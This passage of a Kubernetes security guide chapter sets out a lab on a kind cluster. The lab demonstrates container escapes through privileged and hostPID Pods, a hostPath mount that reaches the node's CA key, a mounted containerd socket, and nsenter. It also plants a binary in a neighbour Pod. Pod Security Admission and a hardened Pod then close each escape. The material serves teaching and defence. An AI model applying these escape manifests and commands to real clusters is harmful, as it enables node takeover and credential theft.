# 02: Pod security and container escape

> What a compromised container can do to the node, shown on a kind cluster: a
> `privileged` Pod, a `hostPID` Pod, a `hostPath` mount of the node's root, a
> mounted runtime socket, and a write into a neighbour's root filesystem. Then
> what closes each one: the
> [baseline](../01-core-workloads/01-pods.md#baseline) on the Pod, and
> **Pod Security Admission** (PSA) on the namespace, at the `restricted` level.
> The lab also tries a user namespace Pod, which did not start on this cluster,
> and the chapter says so.

**Estimated time:** ~50 min read · ~60 min lab (scripted), plus ~10 min for
the migration lab

**Prerequisites:** [Part 05 ch.01](01-authn-authz-rbac.md): RBAC controls who
can ask the API; this chapter controls what a running Pod can do to the
kernel · [Part 01 ch.01](../01-core-workloads/01-pods.md#baseline): the
baseline, field by field ·
[Part 00 ch.02](../00-foundations/02-containers-and-images.md): capabilities,
namespaces and cgroups

**You'll know after this:**

- show what a Pod reaches on the node through each escape, and name the field
  that closes it
- tell the `baseline` and `restricted` standards apart, field by field
- label a namespace `enforce`, `audit` and `warn` at a standard and a version
- keep a workload that needs privilege in its own namespace, with a recorded
  exception
- explain why PodSecurityPolicy is gone and what replaced it
- move a namespace to `restricted` in order: a dry run, warn and audit, fixed
  workloads, then enforce with a pinned version
- read an AdmissionConfiguration, and name its three exemption dimensions:
  usernames, runtime classes and namespaces, and what each does not cover

<!-- tags: security, psa-restricted, container-escape, core-objects, day-2 -->

## Why this exists

[ch.01](01-authn-authz-rbac.md) decided who can ask the API server for what.
This chapter starts after a Pod is running and asks what the process inside a
container can do to the node. A container is a process with namespaces and
cgroups, sharing the node's kernel. Unless the spec says otherwise, it runs as
root, can gain privileges, holds a default set of Linux capabilities, can make
any system call the kernel allows, and writes to its root filesystem. RBAC does
not touch any of that. A catalog process compromised through an application
bug starts with all of it, and a `hostPath`, `hostPID` or `privileged` field in
its spec hands it the node.

Two controls answer this. `securityContext` is how a workload drops those
privileges, and the baseline sets them. Pod Security Admission is the admission
check that refuses a Pod that has not dropped them. 01.01 explains each field
against the threat it answers, so this chapter does not repeat those
explanations. It shows the threats landing, and then the controls stopping
them.

## Mental model

Two halves work together:

- **`securityContext` is the privilege a Pod gives up.** Pod-level fields
  (`runAsNonRoot`, `runAsUser`, `seccompProfile`) and container-level fields
  (`allowPrivilegeEscalation`, `capabilities`, `readOnlyRootFilesystem`,
  `privileged`) sit side by side. A container-level field overrides the
  pod-level one for the same setting.
- **PSA is the floor the namespace enforces.** You label a namespace with one
  of three standards (`privileged`, `baseline` or `restricted`) and one of
  three modes (`enforce`, `audit` or `warn`). You write no rules. Each standard
  is a fixed, versioned list.

The two standards are different lists, not one list with a few extra fields.
`baseline` forbids the known escalations and nothing more. `restricted` forbids
the same escalations and also requires the hardened fields. The table shows
which is which:

| Rule | `baseline` | `restricted` |
|---|---|---|
| `privileged: true` | refused | refused |
| `hostPID`, `hostIPC`, `hostNetwork` | refused | refused |
| `hostPath` volumes | refused | refused; only the listed volume types are allowed |
| capabilities added beyond the runtime's default set | refused | refused; only `NET_BIND_SERVICE` may be added, and `drop: ["ALL"]` is required |
| `seccompProfile` set to `Unconfined` | refused | refused; `RuntimeDefault` or `Localhost` is required |
| `runAsNonRoot: true` | not required | required |
| `allowPrivilegeEscalation: false` | not required | required |
| `readOnlyRootFilesystem: true` | not required | not required |

Neither standard requires `readOnlyRootFilesystem`. The guide's baseline sets
it anyway, but a Pod that meets `restricted` can still write to its root
filesystem, and the lab shows that case below.

The two halves must agree. A namespace that enforces `restricted` admits only
Pods that meet it. A namespace with no Pod Security labels is judged by the
cluster's default, and a stock kind cluster's default is `privileged`, so such
a namespace admits every Pod, including the ones this chapter attacks. The
lab ran on a stock cluster and uses both kinds of namespace. The cluster that
[00.07](../00-foundations/07-local-cluster-setup.md) builds sets `restricted`
as its default, and there an unlabelled namespace behaves like a restricted
one. The labels in this chapter do not depend on that default: each namespace
that needs a level above `restricted` carries it explicitly.

## Threats and controls

Every threat here is a way a running container reaches the node, or another
container on it. The lab lands each one on a kind cluster, then closes it. For
the two rows about privilege escalation and syscalls it reads the control and
does not exploit anything: it prints `NoNewPrivs` and `Seccomp` on the hardened
Pod, as [01.01](../01-core-workloads/01-pods.md#debug-containers) does.

| Threat | Control this chapter teaches | Where it goes deeper |
|---|---|---|
| Root in the container is UID 0 on the node, and reads files the node's root owns | `runAsNonRoot` with a non-zero `runAsUser`; `hostPath` refused | [user namespaces](https://kubernetes.io/docs/concepts/workloads/pods/user-namespaces/); [05.05](05-kernel-isolation.md) |
| A privileged container holds every capability | no `privileged`; `capabilities.drop: ["ALL"]` | [capabilities(7)](https://man7.org/linux/man-pages/man7/capabilities.7.html) |
| `hostPID` shows and signals the node's processes, and with privilege it enters them | no host namespaces | [Pod Security Standards](https://kubernetes.io/docs/concepts/security/pod-security-standards/#baseline) |
| A `hostPath` mount reads the node's files, including a root-only key | no `hostPath` | [Pod Security Standards](https://kubernetes.io/docs/concepts/security/pod-security-standards/#restricted); [05.07](07-admission-control-and-policy-as-code.md) for rules beyond the standards |
| A mounted runtime socket starts, stops and inspects every container on the node | no socket mount, which `restricted` refuses as `hostPath` | [05.07](07-admission-control-and-policy-as-code.md) |
| A neighbour Pod with host access writes into another Pod's root filesystem through `/proc` | no privileged Pod with `hostPID` in any namespace; RBAC over who can create Pods | [ch.01](01-authn-authz-rbac.md) |
| An attacker writes a binary into a running container | `readOnlyRootFilesystem: true` for system paths, `emptyDir` for writes | `/tmp` stays writable and executable, so this field does not end the threat; see the hardened victim section |
| A setuid binary or file capability gains privilege | `allowPrivilegeEscalation: false`, read as `NoNewPrivs` | [no_new_privs](https://docs.kernel.org/userspace-api/no_new_privs.html) |
| A rare syscall reaches the kernel | `seccompProfile: RuntimeDefault`, read as `Seccomp` | [05.05](05-kernel-isolation.md) |
| A Pod with none of the above is admitted at all | Pod Security labels on the namespace | [PSA](https://kubernetes.io/docs/concepts/security/pod-security-admission/) |

## Lab: attack, harden, re-attack

**Start here directly.** From the repository root, `make lab-start CH=05.02`
brings the guide's kind cluster to the start of this lab, and you begin at the
lab header ([how it works](../examples/labs/README.md)). Save the files and
run the commands in `full-guide/`, because the Bookstore check below reads
files by paths that start there. On a cluster that
ran other labs, it also removes what they left, the Bookstore's workloads and
database included.

### Lab header

- **Tier A.** A kind cluster on a Linux host. The node runs Kubernetes v1.37.0
  with containerd 2.3.4 and runc 1.4.3, on Debian 13 with kernel 7.0.0.
  `kubectl` is v1.37.2. This lab has not been run on macOS.
- **Script and transcript.**
  [`labs/05-02.sh`](../examples/security-lab/labs/05-02.sh) runs every command
  below and deletes the namespaces it creates. Its recorded output is
  [`evidence/05-02.txt`](../examples/security-lab/evidence/05-02.txt). Run it
  only against a kind cluster you own. The script refuses any kubectl context
  that is not `kind-*`.
- **Namespaces.** Five, all named `p05-02-*`. `p05-02-attack` enforces
  `privileged`, because the attacks need it. It holds marked, insecure Pods
  only, and the script deletes it at the end. `p05-02-baseline` enforces
  `baseline` and warns on `restricted`. `p05-02-restricted` enforces, audits
  and warns on `restricted`. `p05-02-bookstore` carries the same three labels
  at `restricted`, for the Bookstore check. `p05-02-unlabelled` has no Pod
  Security labels, as a control.
- **What did not work the first time.** A new namespace has no `default`
  ServiceAccount for a moment, and the API server refuses Pods in it until the
  controller creates one. The first run failed that way, so the script now
  waits for each namespace's ServiceAccount before it creates a Pod. Earlier
  runs also timed out on rabbitmq. Its broker raised a memory alarm during
  boot under the 512Mi limit the manifest first had, and port 5672 stayed
  closed past the rollout wait. The manifest now sets a 1Gi limit and a
  startup probe, and the final run reached Ready ([the
  Bookstore](#the-bookstore-under-restricted), below). The user namespace Pod
  never started ([User namespaces](#user-namespaces), below). The first
  recording of the later steps 12a to 12p, on the runner, took three runs.
  The first run failed its own check. It expected a warning from
  `kubectl apply --dry-run=server` of files that were already applied, and
  `kubectl apply` sends no request for an unchanged object, so admission
  never ran. Step 12d now patches the Pod template and the chapter says what
  that showed. The second run passed its checks, but the registry gate
  flagged `p05-02-oldver`, which then carried `privileged` for audit and
  warn. That namespace now carries `restricted` at `v1.18` in all three
  modes, and `p05-02-legacy` has its `baseline` entry in the registry. The
  third run was recorded. A recording on the lab host replaced it, and a
  later recording on a runner, described in the Second recording item below,
  replaced that one.
- **Audit is labelled, not shown.** `p05-02-restricted` carries an `audit`
  label, but the lab captures no audit output. The API server's command line
  has no audit flag, so no audit policy is set on this cluster, and the
  script's first check counts that as `0`.
- **Second recording.** Steps 12a to 12p, in
  [Migrating a namespace to restricted](#migrating-a-namespace-to-restricted)
  and
  [A cluster-wide default and an exemption](#a-cluster-wide-default-and-an-exemption),
  were recorded later by running
  [`labs/05-02-migrate.sh`](../examples/security-lab/labs/05-02-migrate.sh) on
  a GitHub Actions runner, through the `cluster=kind` job of
  `lab-on-runner.yml`, in [run
  50907857379](https://github.com/abd-ulbasit/bookstore-kubernetes-guide/actions/runs/50907857379).
  The runner was Ubuntu 26.04.1 LTS with 4 vCPU and about 16 GiB, and no cloud
  account was involved. Part one, steps 12a to 12i, ran in a kind cluster
  built from the restricted-default config, on Kubernetes v1.37.0 with kubectl
  v1.37.2. Part two, steps 12j to 12p, ran in a second kind cluster,
  `p05-02-psa`, which the script creates with kind v0.33.0. The script checks
  the kind binary against the SHA-256 that the release publishes, and the
  `chmod +x` that makes the binary runnable follows that check in the same
  command, so a binary that fails the check cannot run. It creates four
  namespaces, `p05-02-legacy`, `p05-02-oldver`, `p05-02-plain` and
  `p05-02-exempt`, and one RuntimeClass, `p05-02-exempt-rc`. It refuses a
  kubectl context that is not `kind-*`, and it refuses to start if one of
  those names already exists. After step 12k it stops with exit 2 unless
  kubectl points at `kind-p05-02-psa`, so no root Pod can land in another
  cluster, and its exit trap deletes all of those names. It deletes everything
  it created. This recording replaced an earlier one made on a lab host, after
  the script changed in step 12a. It ran clean on its first attempt, with no
  failed check. It has not been run on macOS. The first transcript section
  names its steps, and the cleanup is the twelfth, so these steps continue as
  12a.
- **Cluster-scoped objects.** The script applies the Bookstore's
  PriorityClasses, which the postgres StatefulSet needs. On a cluster that
  already has them, that apply can reconfigure them to match the file. The
  script leaves them in place, because another lab or the reader may use them.
  Delete them with `kubectl delete priorityclass` when you no longer need them.
- **Cluster name.** The captured output is from a lab cluster named `sf-pilot`,
  so its node is `sf-pilot-control-plane`. A kind cluster you create has its own
  name, and the node name in your output will differ.

The versions come first, so that each claim in this header has a captured
source:

```sh
kubectl version
kubectl get nodes -o custom-columns=NAME:.metadata.name,KUBELET:.status.nodeInfo.kubeletVersion,KERNEL:.status.nodeInfo.kernelVersion,RUNTIME:.status.nodeInfo.containerRuntimeVersion,OS:.status.nodeInfo.osImage
```

<!-- gate: output -->

```
Client Version: v1.37.2
Kustomize Version: v5.8.1
Server Version: v1.37.0
# ...
NAME                     KUBELET   KERNEL             RUNTIME              OS
sf-pilot-control-plane   v1.37.0   7.0.0-38-generic   containerd://2.3.4   Debian GNU/Linux 13 (trixie)
```

Save each manifest below as `<name>.yaml` in one working directory, and run the
commands from there. The lab creates the five namespaces first:

```sh
kubectl create namespace p05-02-attack
kubectl label namespace p05-02-attack pod-security.kubernetes.io/enforce=privileged
kubectl create namespace p05-02-baseline
kubectl label namespace p05-02-baseline pod-security.kubernetes.io/enforce=baseline pod-security.kubernetes.io/enforce-version=latest pod-security.kubernetes.io/warn=restricted pod-security.kubernetes.io/warn-version=latest
kubectl create namespace p05-02-restricted
kubectl label namespace p05-02-restricted pod-security.kubernetes.io/enforce=restricted pod-security.kubernetes.io/enforce-version=latest pod-security.kubernetes.io/audit=restricted pod-security.kubernetes.io/audit-version=latest pod-security.kubernetes.io/warn=restricted pod-security.kubernetes.io/warn-version=latest
kubectl create namespace p05-02-bookstore
kubectl label namespace p05-02-bookstore pod-security.kubernetes.io/enforce=restricted pod-security.kubernetes.io/enforce-version=latest pod-security.kubernetes.io/audit=restricted pod-security.kubernetes.io/audit-version=latest pod-security.kubernetes.io/warn=restricted pod-security.kubernetes.io/warn-version=latest
kubectl create namespace p05-02-unlabelled
```

The attacks run from the smallest field to the largest, so that each Pod shows
what a single field allows.

### Privileged, without a host namespace

First, a default Pod, as a control. It sets no `securityContext`, so it runs as
root with the runtime's defaults. It is in the attack namespace, which admits
it.

<!-- gate: insecure-on-purpose -->

```yaml
# INSECURE ON PURPOSE: a default Pod, root with a writable root filesystem and no securityContext. Lab cluster only.
apiVersion: v1
kind: Pod
metadata:
  name: victim
  namespace: p05-02-attack
spec:
  containers:
    - name: app
      image: busybox@sha256:73aaf090f3d85aa34ee199857f03fa3a95c8ede2ffd4cc2cdb5b94e566b11662  # busybox:1.36
      command: ["sleep", "1800"]
```

Save it as `victim.yaml` and apply it:

```sh
kubectl apply -f victim.yaml
kubectl wait --for=condition=Ready pod/victim -n p05-02-attack --timeout=120s
```

Next, the same runtime with `privileged: true`. It has no `hostPID`, so it
should see only its own processes.

<!-- gate: insecure-on-purpose -->

```yaml
# INSECURE ON PURPOSE: a privileged container with no host namespace. Lab cluster only.
apiVersion: v1
kind: Pod
metadata:
  name: escape-privileged
  namespace: p05-02-attack
spec:
  containers:
    - name: esc
      image: busybox@sha256:73aaf090f3d85aa34ee199857f03fa3a95c8ede2ffd4cc2cdb5b94e566b11662  # busybox:1.36
      command: ["sleep", "3600"]
      securityContext:
        privileged: true
```

Save it as `escape-privileged.yaml`.

```sh
kubectl apply -f escape-privileged.yaml
kubectl wait --for=condition=Ready pod/escape-privileged -n p05-02-attack --timeout=120s
kubectl exec -n p05-02-attack escape-privileged -- awk '/^Cap(Eff|Bnd)/ {print $1, $2}' /proc/self/status
kubectl exec -n p05-02-attack escape-privileged -- sh -c 'ps -o pid,args | head -5'
kubectl exec -n p05-02-attack escape-privileged -- sh -c 'echo devices in privileged: $(ls /dev | wc -l)'
kubectl exec -n p05-02-attack victim -- sh -c 'echo devices in default: $(ls /dev | wc -l)'
```

<!-- gate: output -->

```
pod/escape-privileged created
# ...
pod/escape-privileged condition met
# ...
CapEff: 000001ffffffffff
CapBnd: 000001ffffffffff
# ...
PID   COMMAND
    1 sleep 3600
   20 sh -c ps -o pid,args | head -5
   27 ps -o pid,args
   28 head -5
# ...
devices in privileged: 229
# ...
devices in default: 16
```

Bits 0 to 40 are set in both sets, so the Pod holds the full capability set,
bounding set included. The set includes `CAP_SYS_ADMIN`, which mounts
filesystems, and `CAP_SYS_MODULE`, which loads kernel modules
([capabilities(7)](https://man7.org/linux/man-pages/man7/capabilities.7.html)).
The privileged Pod sees 229 device entries against the default Pod's 16: it
sees the kind node's device nodes. The lab mounts none of them. On a kind node
those devices belong to the machine that runs kind, and this lab does not touch
that machine.

`ps` shows only the Pod's own process table. Without `hostPID`, `sleep` is PID 1
and the victim is invisible to it. Privilege alone does not reach the node's
processes. The next attack adds that.

### hostPID, without privilege

`hostPID: true` puts the Pod in the node container's process table, and nothing
more:

<!-- gate: insecure-on-purpose -->

```yaml
# INSECURE ON PURPOSE: hostPID shares the node's process table with the Pod, and the container keeps the runtime's default capabilities. Lab cluster only.
apiVersion: v1
kind: Pod
metadata:
  name: escape-hostpid
  namespace: p05-02-attack
spec:
  hostPID: true
  containers:
    - name: esc
      image: busybox@sha256:73aaf090f3d85aa34ee199857f03fa3a95c8ede2ffd4cc2cdb5b94e566b11662  # busybox:1.36
      command: ["sleep", "3600"]
```

Save it as `escape-hostpid.yaml`.

```sh
kubectl apply -f escape-hostpid.yaml
kubectl wait --for=condition=Ready pod/escape-hostpid -n p05-02-attack --timeout=120s
kubectl exec -n p05-02-attack escape-hostpid -- sh -c 'ps -o pid,comm' | grep -E '^ *[0-9]+ (kubelet|containerd)$' | sed 's/^ *//'
kubectl exec -n p05-02-attack escape-hostpid -- sh -c '
K=$(pidof kubelet)
kill -0 "$K" && echo "kill -0 kubelet: allowed"
tr "\0" " " < "/proc/$K/cmdline" | cut -c1-40'
kubectl exec -n p05-02-attack escape-hostpid -- nsenter -t 1 -m -- cat /etc/hostname
```

<!-- gate: output -->

```
pod/escape-hostpid created
# ...
pod/escape-hostpid condition met
# ...
137 containerd
748 kubelet
# ...
kill -0 kubelet: allowed
/usr/bin/kubelet --bootstrap-kubeconfig=
# ...
nsenter: can't open '/proc/1/ns/mnt': Permission denied
command terminated with exit code 1
```

The node's `containerd` and `kubelet` are in the Pod's view. `kill -0` sends no
signal, but it makes the permission check a real signal would make
([kill(2)](https://man7.org/linux/man-pages/man2/kill.2.html)), and the check
passed. The kubelet's command line is readable, so any secret a process took as
an argument is visible from this container. That makes `hostPID` an information
leak on its own.

The last command is the deliberate failure. `nsenter` needs to open the node's
mount namespace through `/proc/1/ns/mnt`, and this Pod is not privileged, so the
open is denied. `hostPID` gives visibility. Privilege gives entry, and the next
attack has both.

### hostPath: the node's root, and its CA key

`hostPath: /` mounts the node's filesystem into the Pod. The Pod below drops
every capability and runs as root. It is the simplest form of the attack:

<!-- gate: insecure-on-purpose -->

```yaml
# INSECURE ON PURPOSE: a hostPath mount of the node root, read as root with no capabilities. Lab cluster only.
apiVersion: v1
kind: Pod
metadata:
  name: escape-hostpath
  namespace: p05-02-attack
spec:
  containers:
    - name: esc
      image: busybox@sha256:73aaf090f3d85aa34ee199857f03fa3a95c8ede2ffd4cc2cdb5b94e566b11662  # busybox:1.36
      command: ["sleep", "3600"]
      securityContext:
        capabilities:
          drop: ["ALL"]
      volumeMounts:
        - name: nodefs
          mountPath: /host
          readOnly: true
  volumes:
    - name: nodefs
      hostPath:
        path: /
        type: Directory
```

Save it as `escape-hostpath.yaml`.

The reads below print the Pod's user, its capability set, the node's hostname,
the key's owner and mode, and the first ten bytes of the cluster CA key, which
are the PEM armour. No key material reaches the transcript:

```sh
kubectl apply -f escape-hostpath.yaml
kubectl wait --for=condition=Ready pod/escape-hostpath -n p05-02-attack --timeout=120s
kubectl exec -n p05-02-attack escape-hostpath -- sh -c '
id -u
grep ^CapEff /proc/self/status | tr -s "\t" " "
cat /host/etc/hostname
stat -c "%a %U %n" /host/etc/kubernetes/pki/ca.key
head -c 10 /host/etc/kubernetes/pki/ca.key; echo'
```

<!-- gate: output -->

```
0
CapEff: 0000000000000000
sf-pilot-control-plane
600 root /host/etc/kubernetes/pki/ca.key
-----BEGIN
```

`/host` is the kind node container's root filesystem, not the machine that runs
kind. The hostname confirms it is the control-plane node. The key is mode `600`
and owned by root. The Pod is root, so it owns the read, and it holds no
capability at all. With the CA key an attacker can sign a client certificate for
any user: the API server takes the
[username and groups from the certificate](https://kubernetes.io/docs/reference/access-authn-authz/authentication/#x509-client-certificates),
and the group `system:masters` is
[bound to `cluster-admin`](https://kubernetes.io/docs/reference/access-authn-authz/rbac/#user-facing-roles).

Dropping capabilities did not stop the read. The next Pod changes one thing: it
runs as UID 65532.

<!-- gate: insecure-on-purpose -->

```yaml
# INSECURE ON PURPOSE: the same hostPath mount, run as UID 65532 with no capabilities. Lab cluster only.
apiVersion: v1
kind: Pod
metadata:
  name: escape-hostpath-nonroot
  namespace: p05-02-attack
spec:
  securityContext:
    runAsUser: 65532
    runAsGroup: 65532
  containers:
    - name: esc
      image: busybox@sha256:73aaf090f3d85aa34ee199857f03fa3a95c8ede2ffd4cc2cdb5b94e566b11662  # busybox:1.36
      command: ["sleep", "3600"]
      securityContext:
        capabilities:
          drop: ["ALL"]
      volumeMounts:
        - name: nodefs
          mountPath: /host
          readOnly: true
  volumes:
    - name: nodefs
      hostPath:
        path: /
        type: Directory
```

Save it as `escape-hostpath-nonroot.yaml`.

```sh
kubectl apply -f escape-hostpath-nonroot.yaml
kubectl wait --for=condition=Ready pod/escape-hostpath-nonroot -n p05-02-attack --timeout=120s
kubectl exec -n p05-02-attack escape-hostpath-nonroot -- sh -c '
id -u
grep ^CapEff /proc/self/status | tr -s "\t" " "
cat /host/etc/hostname
stat -c "%a %U %n" /host/etc/kubernetes/pki/ca.key
head -c 10 /host/etc/kubernetes/pki/ca.key; echo'
```

<!-- gate: output -->

```
65532
CapEff: 0000000000000000
sf-pilot-control-plane
600 root /host/etc/kubernetes/pki/ca.key
head: /host/etc/kubernetes/pki/ca.key: Permission denied
```

The key is still owned by root and still mode `600`. A UID 65532 process is
neither its owner nor in its group, so the read is denied, even though the
Pod's capability set is the same empty set. Only the non-root UID changed. It
still reads world-readable node files and sees metadata, so non-root does not
make the mount safe. That is why `restricted` bans the volume type rather than
trying to judge which paths are safe.

### The runtime socket

The containerd socket is the runtime's control API. This Pod mounts it, plus the
node's own `crictl` binary, and is neither privileged nor given a capability:

<!-- gate: insecure-on-purpose -->

```yaml
# INSECURE ON PURPOSE: the containerd socket and crictl mounted into the Pod, which is not privileged. Lab cluster only.
apiVersion: v1
kind: Pod
metadata:
  name: escape-socket
  namespace: p05-02-attack
spec:
  containers:
    - name: esc
      image: busybox@sha256:73aaf090f3d85aa34ee199857f03fa3a95c8ede2ffd4cc2cdb5b94e566b11662  # busybox:1.36
      command: ["sleep", "3600"]
      volumeMounts:
        - name: containerd
          mountPath: /run/containerd/containerd.sock
        - name: crictl
          mountPath: /usr/local/bin/crictl
          readOnly: true
  volumes:
    - name: containerd
      hostPath:
        path: /run/containerd/containerd.sock
        type: Socket
    - name: crictl
      hostPath:
        path: /usr/local/bin/crictl
        type: File
```

Save it as `escape-socket.yaml`.

```sh
kubectl apply -f escape-socket.yaml
kubectl wait --for=condition=Ready pod/escape-socket -n p05-02-attack --timeout=120s
kubectl exec -n p05-02-attack escape-socket -- sh -c '
R=unix:///run/containerd/containerd.sock
echo "containers visible: $(crictl -r $R ps -q 2>/dev/null | wc -l)"
crictl -r $R ps --name kube-apiserver -o table 2>/dev/null |
  grep -o "kube-apiserver-[a-z0-9-]*"'
```

<!-- gate: output -->

```
containers visible: 24
kube-apiserver-sf-pilot-control-plane
```

The socket lists every container on the node, the control plane included. The
lab only lists them. The
[cri-tools documentation](https://github.com/kubernetes-sigs/cri-tools/blob/master/docs/crictl.md)
describes `create`, `start` and `run`, which start new containers on the same
socket, so a reader who holds it can start one that mounts the node's root. The
lab does not do that. The Pod has no privilege and no added capability, which is
why a `hostPath` to the socket is dangerous on its own.

### Privileged with hostPID: the node's namespaces, and a neighbour

Now the two fields together. `privileged` supplies the capabilities, and
`hostPID` supplies the view of every process on the node:

<!-- gate: insecure-on-purpose -->

```yaml
# INSECURE ON PURPOSE: privileged with hostPID, so nsenter can enter the node's namespaces. Lab cluster only.
apiVersion: v1
kind: Pod
metadata:
  name: escape-node
  namespace: p05-02-attack
spec:
  hostPID: true
  containers:
    - name: esc
      image: busybox@sha256:73aaf090f3d85aa34ee199857f03fa3a95c8ede2ffd4cc2cdb5b94e566b11662  # busybox:1.36
      command: ["sleep", "3600"]
      securityContext:
        privileged: true
```

Save it as `escape-node.yaml`.

```sh
kubectl apply -f escape-node.yaml
kubectl wait --for=condition=Ready pod/escape-node -n p05-02-attack --timeout=120s
kubectl exec -n p05-02-attack escape-node -- nsenter -t 1 -m -- cat /etc/hostname
kubectl exec -n p05-02-attack escape-node -- nsenter -t 1 -m -- ls -l /etc/kubernetes/super-admin.conf
kubectl exec -n p05-02-attack escape-node -- nsenter -t 1 -m -- runc --version | head -1
```

<!-- gate: output -->

```
pod/escape-node created
# ...
pod/escape-node condition met
# ...
sf-pilot-control-plane
# ...
-rw------- 1 root root 5666 Oct 30 14:28 /etc/kubernetes/super-admin.conf
# ...
runc version 1.4.3
```

`nsenter -t 1 -m` joins the node's mount namespace from PID 1, so the Pod reads
the node's files as if it were on the node. The admin kubeconfig is root-only,
and the lab reads only its metadata. The `runc` version is read from the node's
own binary, and the user namespace section relies on it.

With `hostPID` the Pod can also see the victim's sleep process. The next command
finds it, follows `/proc/<pid>/root` into the victim's filesystem, and copies
busybox in. Busybox runs an applet chosen by the name it is started under, so
the copy named `busybox` runs as `busybox`:

```sh
kubectl exec -n p05-02-attack escape-node -- sh -c '
VPID=$(ps -o pid,args | awk "\$2==\"sleep\" && \$3==\"1800\" {print \$1}")
set -- $VPID
[ $# = 1 ] || { echo "victim not unique: $VPID"; exit 1; }
echo "victim pid $VPID"
cp /bin/busybox /proc/$VPID/root/tmp/busybox && echo "copied to /tmp/busybox"'
kubectl exec -n p05-02-attack victim -- /tmp/busybox id
```

<!-- gate: output -->

```
victim pid 867048
copied to /tmp/busybox
# ...
uid=0(root) gid=0(root) groups=0(root),10(wheel)
```

The victim runs a binary that nobody shipped with it. Nothing in its spec
changed, and no vulnerability in its own code was needed. The copy never leaves
the kind node container: `/proc/<pid>/root` points into a Pod's filesystem on
that node. The script stops if more than one Pod runs `sleep 1800`, because then
the copy would be ambiguous.

### The same attacks under restricted

Now point the same attack manifests at `p05-02-restricted`, which enforces
`restricted`. A server-side dry run returns the admission verdict without
creating anything. The sed changes only the namespace.

```sh
for f in escape-privileged escape-hostpid escape-hostpath escape-socket escape-node; do
  sed 's/namespace: p05-02-attack/namespace: p05-02-restricted/' $f.yaml |
    kubectl apply --dry-run=server -f -
done
```

<!-- gate: output -->

```
Error from server (Forbidden): error when creating "STDIN": pods "escape-privileged" is forbidden: violates PodSecurity "restricted:latest": privileged (container "esc" must not set securityContext.privileged=true), allowPrivilegeEscalation != false (container "esc" must set securityContext.allowPrivilegeEscalation=false), unrestricted capabilities (container "esc" must set securityContext.capabilities.drop=["ALL"]), runAsNonRoot != true (pod or container "esc" must set securityContext.runAsNonRoot=true), seccompProfile (pod or container "esc" must set securityContext.seccompProfile.type to "RuntimeDefault" or "Localhost")
# ...
Error from server (Forbidden): error when creating "STDIN": pods "escape-hostpid" is forbidden: violates PodSecurity "restricted:latest": host namespaces (hostPID=true), allowPrivilegeEscalation != false (container "esc" must set securityContext.allowPrivilegeEscalation=false), unrestricted capabilities (container "esc" must set securityContext.capabilities.drop=["ALL"]), runAsNonRoot != true (pod or container "esc" must set securityContext.runAsNonRoot=true), seccompProfile (pod or container "esc" must set securityContext.seccompProfile.type to "RuntimeDefault" or "Localhost")
# ...
Error from server (Forbidden): error when creating "STDIN": pods "escape-hostpath" is forbidden: violates PodSecurity "restricted:latest": allowPrivilegeEscalation != false (container "esc" must set securityContext.allowPrivilegeEscalation=false), restricted volume types (volume "nodefs" uses restricted volume type "hostPath"), runAsNonRoot != true (pod or container "esc" must set securityContext.runAsNonRoot=true), seccompProfile (pod or container "esc" must set securityContext.seccompProfile.type to "RuntimeDefault" or "Localhost")
# ...
Error from server (Forbidden): error when creating "STDIN": pods "escape-socket" is forbidden: violates PodSecurity "restricted:latest": allowPrivilegeEscalation != false (container "esc" must set securityContext.allowPrivilegeEscalation=false), unrestricted capabilities (container "esc" must set securityContext.capabilities.drop=["ALL"]), restricted volume types (volumes "containerd", "crictl" use restricted volume type "hostPath"), runAsNonRoot != true (pod or container "esc" must set securityContext.runAsNonRoot=true), seccompProfile (pod or container "esc" must set securityContext.seccompProfile.type to "RuntimeDefault" or "Localhost")
# ...
Error from server (Forbidden): error when creating "STDIN": pods "escape-node" is forbidden: violates PodSecurity "restricted:latest": host namespaces (hostPID=true), privileged (container "esc" must not set securityContext.privileged=true), allowPrivilegeEscalation != false (container "esc" must set securityContext.allowPrivilegeEscalation=false), unrestricted capabilities (container "esc" must set securityContext.capabilities.drop=["ALL"]), runAsNonRoot != true (pod or container "esc" must set securityContext.runAsNonRoot=true), seccompProfile (pod or container "esc" must set securityContext.seccompProfile.type to "RuntimeDefault" or "Localhost")
```

Every line names the fields that one Pod breaks. The first line refuses
`privileged` by name, and the second refuses `hostPID` as `host namespaces`.
Each refusal also lists the hardening fields that Pod leaves unset, because
`restricted` requires them whatever the attack is. A Pod with one host field is
therefore refused for that field and for the hardening it skipped. Nothing was
created, so no attacker ran.

### The hardened victim, and the same neighbour

The neighbour finds its target by its sleep process, so only one victim may run
`sleep 1800` at a time. Delete the default victim, then create the hardened one.
The hardened Pod carries the
[baseline](../01-core-workloads/01-pods.md#baseline) in full: its own
ServiceAccount, a non-root UID, no capabilities, no escalation,
`RuntimeDefault` seccomp, a read-only root and an `emptyDir` for `/tmp`.

```sh
kubectl delete pod victim -n p05-02-attack --wait=true
```

Save the two objects as `victim-hardened.yaml`:

```yaml
apiVersion: v1
kind: ServiceAccount
metadata:
  name: victim-sa
  namespace: p05-02-restricted
automountServiceAccountToken: false
---
apiVersion: v1
kind: Pod
metadata:
  name: victim
  namespace: p05-02-restricted
spec:
  serviceAccountName: victim-sa
  automountServiceAccountToken: false
  securityContext:
    runAsNonRoot: true
    runAsUser: 65532
    runAsGroup: 65532
    seccompProfile:
      type: RuntimeDefault
  containers:
    - name: app
      image: busybox@sha256:73aaf090f3d85aa34ee199857f03fa3a95c8ede2ffd4cc2cdb5b94e566b11662  # busybox:1.36
      command: ["sleep", "1800"]
      securityContext:
        allowPrivilegeEscalation: false
        readOnlyRootFilesystem: true
        capabilities:
          drop: ["ALL"]
      resources:
        requests:
          cpu: 10m
          memory: 16Mi
        limits:
          memory: 32Mi
      volumeMounts:
        - name: tmp
          mountPath: /tmp
  volumes:
    - name: tmp
      emptyDir: {}
```

```sh
kubectl apply -f victim-hardened.yaml
kubectl wait --for=condition=Ready pod/victim -n p05-02-restricted --timeout=120s
```

The victim's own writes come first. Then the read-outs show what the baseline
set:

```sh
kubectl exec -n p05-02-restricted victim -- sh -c 'cp /bin/busybox /usr/bin/implant'
kubectl exec -n p05-02-restricted victim -- sh -c 'cp /bin/busybox /tmp/busybox && /tmp/busybox id'
kubectl exec -n p05-02-restricted victim -- awk '/^(CapEff|NoNewPrivs|Seccomp):/ {print $1, $2}' /proc/self/status
```

<!-- gate: output -->

```
serviceaccount/victim-sa created
pod/victim created
# ...
pod/victim condition met
# ...
cp: can't create '/usr/bin/implant': Read-only file system
command terminated with exit code 1
# ...
uid=65532 gid=65532 groups=65532
# ...
CapEff: 0000000000000000
NoNewPrivs: 1
